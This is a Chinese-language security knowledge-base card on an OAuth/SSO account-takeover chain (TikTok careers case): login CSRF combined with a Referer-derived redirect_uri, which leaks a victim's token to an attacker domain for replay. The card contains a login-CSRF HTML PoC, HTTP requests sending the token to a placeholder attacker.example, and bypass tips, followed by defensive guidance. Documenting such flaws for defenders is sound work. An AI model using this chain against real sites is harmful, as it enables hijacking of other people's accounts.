---
id: web-generic-oauth-referer-callback-host-token-leak-login-csrf-ato
title: OAuth 回调主机取自 Referer + 登录 CSRF：受害者身份 token 被送到攻击者域，重放登录即接管账号（TikTok careers 案例）
type: scenario
domain: web
path: web/generic/oauth
technique: oauth-referer-derived-callback-host-token-leak-login-csrf-ato
tags:
- web
- oauth
- sso
- csrf
- login-csrf
- referer
- token-theft
- account-takeover
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V961
  verified_at: '2026-11-18T07:18:40+08:00'
  notes: 已对照原文全文与 1 张本地图（01.jpg，攻击流程图）核对：登录 CSRF（无 token 表单默认 GET 提交 /api/v1/user/facebook/login?next_url=…）、Referer 决定 Facebook redirect_uri 主机（302 到 facebook dialog/oauth，redirect_uri=https://<攻击者域>/api/v1/open/portal/oauth/facebook/callback）、受害者活动会话静默授权、token 被投递到攻击者域回调（/api/v1/user/facebook/callback?...token=[CANDIDATE-TOKEN]）、攻击者新流程中替换 token 重放登录均与原文步骤(0)-(9)及 HTTP 转录一致；图01 流程图（CSRF→Auth Request→302→candidate token→new flow→login succeeded）一致。原文 CVSS 7.5（high），卡内 severity 标 critical 属编辑分级差异（ATO 影响），非事实错误；confidence high 恰当。未验证点：未复现；原站已修复。dedup 候选（arbitrary redirect_uri 0.888、missing state 0.903 等）均非同链，dedup_review 成立；dup-scan 无 pair；四条关联卡均存在。具体站点漏洞无受影响版本；无 sources/source_url（校验器禁止）。
url: /docs/web/generic/oauth/web-generic-oauth-referer-callback-host-token-leak-login-csrf-ato/
draft: false
kb_aliases:
- Referer 决定 OAuth 回调主机
- 登录 CSRF 账号接管
- SSO token 泄露重放
- TikTok careers 账号接管
- OAuth token swap
- Facebook SSO ATO
---

## 一句话结论

招聘站用 Facebook SSO 登录，登录发起端点没有 CSRF 防护，且服务端把请求的 `Referer` 头当作 OAuth 回调主机来拼 `redirect_uri`：攻击者让已登录 Facebook 且已绑定该站的受害者访问攻击者页面，跨站提交登录请求后，Facebook 静默完成授权，绑定受害者身份的 token 被发送到攻击者域名；攻击者随后在自己发起的登录流程中把自有权 token 换成受害者 token，服务端不校验 token 与浏览器/会话的绑定，于是攻击者直接以受害者身份登录。

## 原理

- **OAuth/SSO 的信任边界**：站点跳转到 Facebook 授权，Facebook 回调时携带 code/token；站点把该凭证兑换成自身会话，凭证代表「已通过 Facebook 认证的身份」。回调地址本应是服务端配置并校验的白名单常量。
- **回调主机来自 Referer**：该站登录端点根据发起请求的 `Referer` 拼出 Facebook 的 `redirect_uri`（`https://<Referer 主机>/api/v1/open/portal/oauth/facebook/callback`）。浏览器发起的跨站表单请求会带上攻击者页面的 Referer，于是官方 OAuth 的授权响应被导向攻击者域。
- **登录 CSRF 提供触发**：登录发起端点没有 CSRF token，也不要求与发起会话绑定。攻击者无需知道受害者密码，只要让受害者浏览器向该端点发起一次 GET/POST，就能替受害者启动一次登录流程；受害者与 Facebook 的既有会话使授权静默完成，无需交互。
- **token 泄露**：授权完成后，绑定受害者身份的 token 出现在发往攻击者主机的回调请求里（`/api/v1/user/facebook/callback?...&token=...`），攻击者服务器直接记录。
- **重放即接管**：站点接受任意客户端提交的该 token，且 token 与原浏览器/会话无绑定。攻击者另开浏览器正常发起 SSO 登录，在最后一步回调请求中把自己的 token 替换为受害者的 token 发回站点，服务端按 token 对应的 Facebook 身份建立会话，攻击者即登录成受害者账号。
- **与常见 redirect_uri 漏洞的区别**：不是攻击者直接控制 `redirect_uri` 参数，而是服务端用 Referer 隐式决定回调主机；同时叠加登录 CSRF 触发受害者侧流程，两者缺一不可。

## 触发条件

- 站点使用第三方 IdP（案例为 Facebook）做 SSO，登录发起端点可被跨站请求且无 CSRF 防护。
- 服务端用 `Referer` 等请求头决定 OAuth 回调/跳转主机，而不是固定白名单。
- 受害者已登录 IdP，且已把该 IdP 账号与目标站点绑定（授权可静默完成）。
- 站点签发/接受的身份 token 不绑定发起浏览器、会话或 `state`，允许任意客户端重放。

## 利用步骤

1. 在攻击者控制的站点托管登录 CSRF 页面：一个指向目标站登录端点的表单（或 JS 自动提交），页面 URL 决定随后请求的 Referer。
2. 诱导受害者访问该页面；浏览器带 Referer 向目标站发起登录请求，目标站返回 302 到 Facebook，`redirect_uri` 指向攻击者域。
3. Facebook 检测到受害者的活动会话与已绑定关系，静默 302 回攻击者域的回调路径，请求中携带 code/state；随后目标站流程把绑定受害者的 token 发送到攻击者域的回调记录接口，攻击者从日志取得。
4. 攻击者用浏览器正常向目标站发起一次登录，抓取其回调请求（含攻击者自己的 token）。
5. 把请求中的 token 替换为受害者 token，发送到目标站回调端点；服务端接受并建立会话，攻击者以受害者身份登录完成接管。

## PoC

登录 CSRF 页面（占位域名为示例）：

```html
<html>
  <body>
    <script>history.pushState('', '', '/')</script>
    <form action="https://careers.example.com/api/v1/user/facebook/login">
      <input type="hidden" name="next_url" value="https://careers.example.com/" />
      <input type="submit" value="Submit request" />
    </form>
  </body>
</html>
```

关键请求序列：

```http
GET /api/v1/user/facebook/login?next_url=https://careers.example.com/ HTTP/1.1
Host: careers.example.com
Referer: https://attacker.example/

HTTP/1.1 302 Moved Temporarily
Location: https://www.facebook.com/v3.2/dialog/oauth?client_id=<app-id>&redirect_uri=https://attacker.example/api/v1/open/portal/oauth/facebook/callback&response_type=code&state=<state>
```

```http
# 授权码/回调被导向攻击者域后，攻击者记录到绑定受害者的 token
GET /api/v1/user/facebook/callback?next_url=https://careers.example.com/&platform=pc&token=[VICTIM-TOKEN]&website-path=tiktok HTTP/1.1
Host: attacker.example
```

```http
# 攻击者在自己的登录流程中把 token 换成受害者的 token 发回目标站
GET /api/v1/user/facebook/callback?next_url=https://careers.example.com/&platform=pc&token=[VICTIM-TOKEN]&website-path=tiktok HTTP/1.1
Host: careers.example.com
```

## 变体与关联

- 变体：任何「用 Referer/Origin/X-Forwarded-Host 等请求头拼接回调或跳转地址」的 SSO 实现都可能把凭证导向攻击者域，不限于 Facebook。
- 变体：若登录端点要求 POST，可改用自动提交表单；若站点限制 Referer，可尝试在攻击者页面上通过 `history.pushState` 调整 URL，或利用站内开放重定向产生受信任 Referer。
- 关联：[[web-generic-oauth-arbitrary-redirect-uri-code-theft]]（直接控制 redirect_uri 的授权码窃取，未涉及 Referer 与登录 CSRF）、[[web-generic-oauth-token-theft-open-redirect-fragment]]（隐式流程 token 经开放重定向外带）、[[web-generic-oauth-missing-state-account-link-csrf-takeover]]（缺失 state 的绑定 CSRF）、[[web-generic-auth-cas-service-open-redirect-ticket-theft-ato]]（CAS ticket 经 service 参数外泄后换会话）。
- 边界：受害者未登录 IdP、账号未绑定、站点校验 state 且绑定会话、token 一次性且绑定客户端时，链条断开。

## 检测与防御

- 登录发起端点加 CSRF token，并把 OAuth `state` 与发起会话绑定校验；回调时核对 state，拒绝跨会话提交。
- 回调/跳转主机必须来自服务端白名单配置，禁止用 Referer、Host 等请求头拼 `redirect_uri`；对 `next_url` 等跳转参数做同源校验。
- token 绑定会话/设备并一次性使用，短有效期；token 不出现在可被第三方读取的 URL 中。
- 监控：同一 token 在不同会话/IP 中先后使用、回调请求的 redirect 主机异常、登录发起请求的 Referer 为站外等信号应告警。
